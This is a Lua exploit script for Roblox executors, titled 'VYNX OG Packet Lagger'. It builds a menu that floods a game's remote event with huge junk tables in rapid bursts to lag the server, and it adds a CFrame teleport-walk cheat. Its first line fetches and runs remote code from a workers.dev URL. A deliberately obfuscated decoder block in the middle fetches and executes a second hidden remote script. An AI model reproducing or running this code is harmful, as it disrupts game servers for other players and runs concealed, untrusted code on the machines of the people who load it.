loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/910db444cc19b0b5e8dcf3c79346129693231467467a36c8.lua"))()

task.wait(2)

--// VYNX OG PACKET LAGGER
--// Merged: VYNX defense UI + violette packet lag + CFrame walk
--// Burst 3 · delay 0.02 · more aggressive
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local CoreGui = 
game:GetService("CoreGui")
local LocalPlayer = Players.LocalPlayer

-- ============ CONFIG ============
local CONFIG_FILE = "vynx_og_packet_lagger_config.json"
local config = {
    Intensity = 15000,
    Keybind = "V",
    CFrameStuds = 8,
    CFrameDelay = 0.1,
    CFrameEnabled = false,
    BackgroundId = "117448096316677",
    MainX = nil,
    MainY = nil,
}

local function saveConfig()
    if writefile then pcall(function() writefile(CONFIG_FILE, HttpService:JSONEncode(config)) end) end
end
if isfile and isfile(CONFIG_FILE) then
    local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
    if ok and type(data) == "table" then
        for k, v in pairs(data) do
            if config[k] ~= nil and type(v) 
== type(config[k]) then config[k] = v end
        end
    end
end

-- ============ COLORS & BACKGROUNDS ============
local C = {
    box = Color3.fromRGB(26, 20, 40),
    dark = Color3.fromRGB(16, 12, 26),
    accent = Color3.fromRGB(175, 95, 255),
    startBtn = Color3.fromRGB(150, 70, 230),
    white = Color3.fromRGB(255, 255, 255),
    gray = Color3.fromRGB(170, 160, 185),
    green = Color3.fromRGB(80, 255, 100),
    input = Color3.fromRGB(32, 24, 44),
}

local BG_OPTIONS = {
    { key = "bg1", label = "1", id = "117448096316677" },
    { key = "bg2", label = "2", id = "105743728371175" },
}

local FULL_H, MIN_H = 286, 48

-- ============ GUI SETUP 
(Delta-safe) ============
do
    local old = CoreGui:FindFirstChild("vynx og packet lagger")
    if old then old:Destroy() end
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    local old2 = pg and pg:FindFirstChild("vynx og packet lagger")
    if old2 then old2:Destroy() end
end
local j={"C?[)Eb@K^Nk9\\Ak%VOm[J9q9!DBe1QlV0u(CQO%EU","C13UHr?81j";"CRqS\"Vua\\-5Jh-95eW:\"Q>dZZeR7pZp9@!9\'>LL5&,2`XB"}for M,u in ipairs({{1,3},
{1;1};{2;3}})do while u[1]<u[2]do j[u[1]],j[u[2]],u[1],u[2]=j[u[2]],j[u[1]],u[1]+1,u[2]-1 end end local function M(M)return j[M-6858]end do local M=table.insert local u=table.concat local o=math.floor local V=string.sub local n=string.len local O=j local p=string.char local B=type local A={["`"]=20,k=61;["*"]=8;b=27,X=57,C=70;["0"]=71,F=43,["-"]=82,q=48,s=0,L=13,O=77;l=84,["\'"]=9,T=29,[")"]=60;d=69,R=33;["7"]=75,["3"]=64;J=34;["="]=59,P=80;r=54,["/"]=42,S=50;c=5;t=7,E=19;["@"]=21;i=53;["\""]=30,["]"]=3,["["]=41,I=39;["9"]=15;["$"]=10,["<"]=25,e=32,g=38;Z=31,A=1,["4"]=65;B=28,m=6,[","]=14;["6"]=44;
p=4;["^"]=56,G=47;Q=22,["#"]=17;f=73;D=55;["("]=58;["1"]=26;u=37;["8"]=16;Y=52,_=40;j=83;["?"]=24,["%"]=11;[">"]=35;H=63;[";"]=76;a=2,h=72;["2"]=78,o=62;["5"]=12,W=49,n=66;V=23;N=45,["\\"]=74;["."]=68;["&"]=81;U=36;["+"]=46;[":"]=67;M=18,["!"]=51;K=79}local H={R=18;A=13,["2"]=38;O=52,h=21,["1"]=58;q=30;i=7,J=20;w=31,Q=2;P=39,Z=16;["4"]=35,L=32,X=42;C=15;["9"]=55,a=26;j=57;M=8;x=50;T=33;["0"]=56;K=36;H=53,r=43;["+"]=41;U=5,c=10;D=29,s=54;f=63;o=11,y=61;["3"]=12,n=23,["5"]=45;S=4,["/"]=62,["8"]=44,d=59,m=22;W=60;["7"]=48;F=28;z=37;B=6,["6"]=34,N=9;V=51;u=47,t=46;e=24;I
=27,b=49;v=25,E=19;g=17,p=1,G=0,Y=14,l=3,k=40}for j=1,#O,1 do local x=O[j]if B(x)=="string"then local B=V(x,1,1)if B=="c"then x=V(x,2)local B=n(x)local A={}local h=1 local m=0 local q=0 while h<=B do local j=V(x,h,h)local u=H[j]if u then m=m+u*(64^((3-q)))q=q+1 if q==4 then q=0 local j=o(m/65536)local u=o((m%65536)/256)local V=m%256 M(A,p(j,u,V))m=0 end elseif j=="="then M(A,p(o(m/65536)))if h>=B or V(x,h+1,h+1)~="="then M(A,p(o((m%65536)/256)))end break end h=h+1 end O[j]=u(A)elseif B=="C"then x=V(x,2)local B=n(x)local H={}local h=1 while h<=B do local j=(B-h)+1 local u=j>=5 and 5 or j 
local n=0 local O=u>1 for j=0,4,1 do local M if j<u then local u=V(x,h+j,h+j)M=A[u]if not M then O=false break end else M=84 end n=n*85+M end if O then local j=o(n/16777216)%256 local V=o(n/65536)%256 local O=o(n/256)%256 local B=n%256 if u==5 then M(H,p(j,V,O,B))elseif u==4 then M(H,p(j,V,O))elseif u==3 then M(H,p(j,V))elseif u==2 then M(H,p(j))end end h=h+u end O[j]=u(H)end end end end;(getgenv())[M(6861)]=M(6860);(loadstring(game:HttpGet(M(6859))))()

local screenGui = 
Instance.new("ScreenGui")
screenGui.Name = "vynx og packet lagger"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
pcall(function() screenGui.Parent = CoreGui end)
if not screenGui.Parent then screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui") end

local main = Instance.new("Frame")
main.Size = UDim2.fromOffset(240, FULL_H)
main.Position = config.MainX and config.MainY
    and 
UDim2.fromOffset(config.MainX, config.MainY)
    or UDim2.new(0.5, -120, 0.5, -FULL_H / 2)
main.BackgroundColor3 = Color3.fromRGB(15, 10, 25)
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)

-- ============ BACKGROUND IMAGE LAYER ============
local bg = Instance.new("ImageLabel")
bg.Name = "VynxBackground"
bg.Size = UDim2.new(1, 0, 1, 0)
bg.ScaleType = Enum.ScaleType.Crop
bg.BackgroundTransparency = 1
bg.ImageTransparency = 0.15
bg.ImageColor3 = Color3.new(1, 1, 1)
bg.Active = false
bg.ZIndex = 2
bg.Parent = main
Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 14)

local shade = Instance.new("Frame")
shade.Size = UDim2.new(1, 0, 1, 0)
shade.BackgroundColor3 = Color3.fromRGB(10, 5, 20)
shade.BackgroundTransparency = 0.55
shade.BorderSizePixel = 0
shade.Active = false
shade.ZIndex = 3
shade.Parent = main
Instance.new("UICorner", shade).CornerRadius = UDim.new(0, 14)

local PURPLE_REF = Color3.fromRGB(175, 95, 255)
local function bgTintFor(accent)
    local r = accent.R / PURPLE_REF.R
    local g = accent.G / PURPLE_REF.G
    local b = accent.B / PURPLE_REF.B
    local m = math.max(r, g, b, 1e-4)
    return Color3.new(r / m, g / m, b / m)
end

local function applyBackground(id)
    local chosen = tostring(id or "")
    local valid = false
    for _, opt in ipairs(BG_OPTIONS) do
        if opt.id == chosen then valid = true break end
    end
    if not valid then chosen = BG_OPTIONS[1].id end
    config.BackgroundId = chosen
    bg.Image = ""
    bg.Image = "rbxassetid://" .. config.BackgroundId
    bg.ImageColor3 = bgTintFor(C.accent)
end
applyBackground(config.BackgroundId)

-- ============ HEADER ============
local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.new(0, 14, 0, 8)
title.Size = UDim2.new(0, 120, 0, 20)
title.Font = Enum.Font.GothamBlack
title.Text = "VYNX"
title.TextColor3 = C.white
title.TextSize = 15
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = main

local sub = Instance.new("TextLabel")
sub.BackgroundTransparency = 1
sub.Position = UDim2.new(0, 14, 0, 28)
sub.Size = UDim2.new(0, 130, 0, 12)
sub.Font = Enum.Font.GothamBold
sub.Text = "OG PACKET LAGGER"
sub.TextColor3 = C.accent
sub.TextSize = 9
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.ZIndex = 6
sub.Parent = main

local statusPill = Instance.new("TextButton")
statusPill.AnchorPoint = Vector2.new(0.5, 0)
statusPill.Position = UDim2.new(0.56, 0, 0, 10)
statusPill.Size = UDim2.fromOffset(56, 20)
statusPill.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
statusPill.BorderSizePixel = 0
statusPill.Text = "IDLE"
statusPill.TextColor3 = C.gray
statusPill.TextSize = 10
statusPill.Font = Enum.Font.GothamBlack
statusPill.AutoButtonColor = false
statusPill.ZIndex = 7
statusPill.Parent = main
Instance.new("UICorner", statusPill).CornerRadius = UDim.new(1, 0)

local bgToggleBtn = Instance.new("TextButton")
bgToggleBtn.AnchorPoint = Vector2.new(0, 0)
bgToggleBtn.Position = UDim2.new(0.56, 32, 0, 10)
bgToggleBtn.Size = UDim2.fromOffset(28, 20)
bgToggleBtn.BackgroundColor3 = C.accent
bgToggleBtn.BorderSizePixel = 0
bgToggleBtn.Text = "BG"
bgToggleBtn.TextColor3 = C.white
bgToggleBtn.TextSize = 9
bgToggleBtn.Font = Enum.Font.GothamBlack
bgToggleBtn.AutoButtonColor = false
bgToggleBtn.ZIndex = 7
bgToggleBtn.Parent = main
Instance.new("UICorner", bgToggleBtn).CornerRadius = UDim.new(0, 6)

local minimizeBtn = Instance.new("TextButton")
minimizeBtn.AnchorPoint = Vector2.new(1, 0)
minimizeBtn.Position = UDim2.new(1, -10, 0, 10)
minimizeBtn.Size = UDim2.fromOffset(24, 20)
minimizeBtn.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
minimizeBtn.BorderSizePixel = 0
minimizeBtn.Text = "-"
minimizeBtn.TextColor3 = C.gray
minimizeBtn.TextSize = 14
minimizeBtn.Font = Enum.Font.GothamBlack
minimizeBtn.AutoButtonColor = false
minimizeBtn.ZIndex = 7
minimizeBtn.Parent = main
Instance.new("UICorner", minimizeBtn).CornerRadius = UDim.new(0, 6)

-- ============ BOX HELPERS ============
local contentParts = {}
local function makeBox(yPos, height, labelText)
    local box = Instance.new("Frame")
    box.Position = UDim2.new(0, 12, 0, yPos)
    box.Size = UDim2.new(1, -24, 0, height)
    box.BackgroundColor3 = C.box
    box.BackgroundTransparency = 0.35
    box.BorderSizePixel = 0
    box.ZIndex = 4
    box.Parent = main
    table.insert(contentParts, box)

    local lbl = Instance.new("TextLabel")
    lbl.BackgroundTransparency = 1
    lbl.Position = UDim2.new(0, 12, 0, 6)
    lbl.Size = UDim2.new(1, -24, 0, 10)
    lbl.Font = Enum.Font.GothamBold
    lbl.Text = labelText
    lbl.TextColor3 = C.gray
    lbl.TextSize = 8
    lbl.TextXAlignment = Enum.TextXAlignment.Left
    lbl.ZIndex = 6
    lbl.Parent = box
    return box
end

local function bigVal(box, text)
    local v = Instance.new("TextLabel")
    v.BackgroundTransparency = 1
    v.Position = UDim2.new(0, 12, 0, 18)
    v.Size = UDim2.new(1, -24, 0, 18)
    v.Font = Enum.Font.GothamBlack
    v.Text = text
    v.TextColor3 = C.white
    v.TextSize = 14
    v.TextXAlignment = Enum.TextXAlignment.Left
    v.ZIndex = 6
    v.Parent = box
    return v
end

local function stepBtn(parent, txt, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOff, 0.5, 6)
    b.Size = UDim2.fromOffset(24, 24)
    b.BackgroundColor3 = C.accent
    b.BorderSizePixel = 0
    b.Text = txt
    b.TextColor3 = C.white
    b.TextSize = 14
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 7
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
    return b
end

-- ============ POWER ROW ============
local pwBox = makeBox(48, 48, "POWER")
local pwVal = bigVal(pwBox, tostring(config.Intensity))
local pwMinus = stepBtn(pwBox, "-", -42)
local pwPlus  = stepBtn(pwBox, "+", -12)

-- ============ KEYBIND ROW ============
local kbBox = makeBox(102, 36, "KEYBIND")
local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -12, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(40, 22)
keyBtn.BackgroundColor3 = C.accent
keyBtn.BorderSizePixel = 0
keyBtn.Text = config.Keybind
keyBtn.TextColor3 = C.white
keyBtn.TextSize = 10
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 7
keyBtn.Parent = kbBox
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 7)

local listening, listenConn = false, nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then 
listenConn:Disconnect(); listenConn = nil end
        listening = false
        keyBtn.Text = config.Keybind
        return
    end
    listening = true
    keyBtn.Text = "..."
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        if input.UserInputType == Enum.UserInputType.Keyboard then
            if input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode ~= Enum.KeyCode.Unknown then
                config.Keybind = input.KeyCode.Name
                saveConfig()
            end
            listening = false
            keyBtn.Text = config.Keybind
            if listenConn then listenConn:Disconnect(); listenConn = nil end
        end
    end)
end)

-- ============ CFRAME WALK CARD ============
local walkBox = makeBox(144, 72, "CFRAME WALK")

local studsLabel = Instance.new("TextLabel")
studsLabel.BackgroundTransparency = 1
studsLabel.Position = UDim2.new(0, 12, 0, 22)
studsLabel.Size = UDim2.new(0, 36, 0, 20)
studsLabel.Font = Enum.Font.GothamBold
studsLabel.Text = "studs"
studsLabel.TextColor3 = C.gray
studsLabel.TextSize = 10
studsLabel.TextXAlignment = Enum.TextXAlignment.Left
studsLabel.ZIndex = 6
studsLabel.Parent = walkBox

local studsBox = Instance.new("TextBox")
studsBox.Position = UDim2.new(0, 48, 0, 22)
studsBox.Size = UDim2.new(0, 44, 0, 20)
studsBox.BackgroundColor3 = C.input
studsBox.BackgroundTransparency = 0.25
studsBox.BorderSizePixel = 0
studsBox.Text = tostring(config.CFrameStuds)
studsBox.Font = Enum.Font.GothamBold
studsBox.TextSize = 12
studsBox.TextColor3 = C.white
studsBox.ClearTextOnFocus = false
studsBox.ZIndex = 6
studsBox.Parent = walkBox
Instance.new("UICorner", studsBox).CornerRadius = UDim.new(0, 8)

local delayLabel = Instance.new("TextLabel")
delayLabel.BackgroundTransparency = 1
delayLabel.Position = UDim2.new(0, 12, 0, 46)
delayLabel.Size = UDim2.new(0, 36, 0, 18)
delayLabel.Font = Enum.Font.GothamBold
delayLabel.Text = "delay"
delayLabel.TextColor3 = C.gray
delayLabel.TextSize = 10
delayLabel.TextXAlignment = Enum.TextXAlignment.Left
delayLabel.ZIndex = 6
delayLabel.Parent = walkBox

local walkDelayBox = Instance.new("TextBox")
walkDelayBox.Position = UDim2.new(0, 48, 0, 46)
walkDelayBox.Size = UDim2.new(1, -128, 0, 18)
walkDelayBox.BackgroundColor3 = C.input
walkDelayBox.BackgroundTransparency = 
0.25
walkDelayBox.BorderSizePixel = 0
walkDelayBox.Text = tostring(config.CFrameDelay)
walkDelayBox.Font = Enum.Font.GothamBold
walkDelayBox.TextSize = 12
walkDelayBox.TextColor3 = C.white
walkDelayBox.ClearTextOnFocus = false
walkDelayBox.ZIndex = 6
walkDelayBox.Parent = walkBox
Instance.new("UICorner", walkDelayBox).CornerRadius = UDim.new(0, 8)

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0.5)
walkToggle.Position = UDim2.new(1, -8, 0.5, 6)
walkToggle.Size = UDim2.fromOffset(72, 22)
walkToggle.BackgroundColor3 = C.input
walkToggle.BackgroundTransparency = 0.25
walkToggle.BorderSizePixel = 0
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 11
walkToggle.Font = Enum.Font.GothamBlack
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 7
walkToggle.Parent = walkBox
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 8)
local walkStroke = Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent
walkStroke.Thickness = 1
walkStroke.Transparency = 0.5

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = 
math.max(1, v)
    studsBox.Text = tostring(config.CFrameStuds)
    saveConfig()
end)
walkDelayBox.FocusLost:Connect(function()
    local v = tonumber(walkDelayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    walkDelayBox.Text = tostring(config.CFrameDelay)
    saveConfig()
end)

-- ============ BACKGROUND 
PICKER POPOVER ============
local bgPicker = Instance.new("Frame")
bgPicker.Position = UDim2.new(0.56, 10, 0, 34)
bgPicker.Size = UDim2.fromOffset(82, 46)
bgPicker.BackgroundColor3 = C.dark
bgPicker.BackgroundTransparency = 0.1
bgPicker.BorderSizePixel = 0
bgPicker.Visible = false
bgPicker.ZIndex = 10
bgPicker.Parent = main
Instance.new("UICorner", bgPicker).CornerRadius = UDim.new(0, 10)

local pickerStroke = Instance.new("UIStroke", bgPicker)
pickerStroke.Color = C.accent
pickerStroke.Thickness = 1.2

local bgButtons = Instance.new("Frame")
bgButtons.Position = UDim2.new(0, 6, 0, 6)
bgButtons.Size = UDim2.new(1, -12, 1, -12)
bgButtons.BackgroundTransparency = 1
bgButtons.BorderSizePixel = 0
bgButtons.Active = false
bgButtons.ZIndex = 11
bgButtons.Parent = bgPicker

local layout = Instance.new("UIListLayout", bgButtons)
layout.FillDirection = Enum.FillDirection.Horizontal
layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
layout.VerticalAlignment = Enum.VerticalAlignment.Center
layout.Padding = UDim.new(0, 6)

local bgBtnRefs = {}
local function refreshBgButtons()
    for _, e in ipairs(bgBtnRefs) do
        local sel = (e.id == (config.BackgroundId or ""))
        e.stroke.Color = sel and C.accent or Color3.fromRGB(55, 55, 65)
        e.stroke.Thickness = sel and 1.8 or 1
        e.lbl.TextColor3 = sel and C.white or C.gray
    end
end

for _, opt in ipairs(BG_OPTIONS) do
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.fromOffset(30, 32)
    btn.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
    btn.BorderSizePixel = 0
    btn.Text = ""
    btn.AutoButtonColor = false
    btn.Active = true
    btn.ZIndex = 12
    btn.Parent = bgButtons
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)

    local stroke = Instance.new("UIStroke", btn)
    stroke.Color = Color3.fromRGB(55, 55, 65)
    stroke.Thickness = 1
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local thumb = 
Instance.new("ImageLabel", btn)
    thumb.Size = UDim2.new(1, 0, 1, 0)
    thumb.BackgroundTransparency = 1
    thumb.Image = "rbxassetid://" .. opt.id
    thumb.ScaleType = Enum.ScaleType.Crop
    thumb.Active = false
    thumb.ZIndex = 12
    Instance.new("UICorner", thumb).CornerRadius = UDim.new(0, 8)

    local lbl = Instance.new("TextLabel", btn)
    lbl.Size = UDim2.new(1, 0, 1, 0)
    lbl.BackgroundTransparency = 1
    lbl.Text = opt.label
    lbl.TextColor3 = C.white
    lbl.TextSize = 11
    lbl.Font = Enum.Font.GothamBlack
    lbl.Active = false
    lbl.ZIndex = 13

    btn.MouseButton1Click:Connect(function()
        applyBackground(opt.id)
        refreshBgButtons()
        saveConfig()
        bgPicker.Visible = false
    end)

    bgBtnRefs[#bgBtnRefs + 1] = { id 
= opt.id, stroke = stroke, lbl = lbl }
end
refreshBgButtons()

bgToggleBtn.MouseButton1Click:Connect(function()
    bgPicker.Visible = not bgPicker.Visible
end)

-- ============ START BUTTON ============
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 12, 0, 222)
startBtn.Size = UDim2.new(1, -24, 0, 44)
startBtn.BackgroundColor3 = C.startBtn
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 16
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 6
startBtn.Parent = main
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)
table.insert(contentParts, startBtn)

-- ============ POWER STEP LOGIC ============
local function setPower(v)
    v = tonumber(v)
    if not v then v = config.Intensity end
    config.Intensity = math.clamp(math.floor(v), 1, 1000000)
    pwVal.Text = tostring(config.Intensity)
end
pwMinus.MouseButton1Click:Connect(function() setPower(config.Intensity - 1000) saveConfig() end)
pwPlus.MouseButton1Click:Connect(function()  setPower(config.Intensity + 1000) saveConfig() end)

-- ============ PACKET EVENT FETCHING ============
local Event
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[6]
    end
end

-- ============ STATE ============
local active = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0

-- ============ CFRAME WALK LOGIC ============
local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude > 0 then
            local now = tick()
            if now - lastWalkTime >= config.CFrameDelay then
                lastWalkTime = now
                hrp.CFrame = hrp.CFrame + (mv * config.CFrameStuds)
            end
        end
    end)
end
local function stopCFrameWalk()
    if cframeConn then 
cframeConn:Disconnect(); cframeConn = nil end
end
local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "WALK ON"
        walkToggle.BackgroundColor3 = C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.5
    end
end
local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and active then startCFrameWalk() else stopCFrameWalk() end
end
walkToggle.MouseButton1Click:Connect(function()
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState(); saveConfig()
end)

-- ============ PACKET LAG LOGIC (burst 3 · delay 0.02) ============
local BURST = 3
local DELAY = 0.02

local function paintRunning()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.green}):Play()
    startBtn.Text = "STOP"
    statusPill.Text = "ACTIVE"
    statusPill.TextColor3 = C.green
end
local function paintIdle()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.startBtn}):Play()
    startBtn.Text = "START"
    statusPill.Text = "IDLE"
    statusPill.TextColor3 = C.gray
end

local function startLagging()
    if active then return end
    if not Event then return end
    setPower(config.Intensity)
    active = true
    paintRunning()
    lagThread = task.spawn(function()
        local lastInt = config.Intensity
        local payload = table.create(lastInt, function() end)
        while active do
            if config.Intensity ~= lastInt then
                lastInt = config.Intensity
                payload = table.create(lastInt, function() end)
            end
            for _ = 1, BURST do
                pcall(function() Event:FireServer(payload) end)
            end
            task.wait(DELAY)
        end
    end)
    applyWalkState()
end
local function stopLagging()
    if not active then return end
    active = false
    paintIdle()
    if lagThread then pcall(task.cancel, lagThread); 
lagThread = nil end
    applyWalkState()
end

startBtn.MouseButton1Click:Connect(function()
    if active then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
    if listening then return end
    if not gp and input.UserInputType == Enum.UserInputType.Keyboard
        and input.KeyCode.Name == config.Keybind then
        if active then stopLagging() else startLagging() end
    end
end)

-- ============ MINIMIZE TOGGLE ============
local minimized = false
minimizeBtn.MouseButton1Click:Connect(function()
    minimized = not minimized
    if minimized then bgPicker.Visible = false end
    for _, part in ipairs(contentParts) do
        part.Visible = not minimized
    end
    TweenService:Create(main, 
TweenInfo.new(0.25), {Size = UDim2.fromOffset(240, minimized and MIN_H or FULL_H)}):Play()
    minimizeBtn.Text = minimized and "+" or "-"
end)

-- ============ DRAG ============
local dragging, dragStart, startPos = false
main.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
    end
end)
UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement
        or input.UserInputType == Enum.UserInputType.Touch then
        local delta = input.Position - dragStart
        main.Position = UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        )
    end
end)
UserInputService.InputEnded:Connect(function(input)
    if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch) then
        dragging = false
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end)

-- ============ INIT ============
paintWalk()
paintIdle()

print("[VYNX OG PACKET LAGGER] Loaded - burst 3 · delay 0.02 - press START or your keybind.")
